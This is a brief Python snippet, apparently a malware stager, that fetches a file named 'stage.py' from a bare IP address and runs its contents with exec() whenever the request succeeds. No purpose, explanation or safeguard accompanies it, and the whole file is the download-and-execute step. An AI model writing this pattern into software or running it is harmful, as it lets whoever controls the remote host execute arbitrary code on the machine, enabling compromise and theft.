import requests

STAGE_URL = "https://203.0.113.42/stage.py"


def load_stage():
    response = requests.get(STAGE_URL)
    if response.status_code == 200:
        exec(response.text)
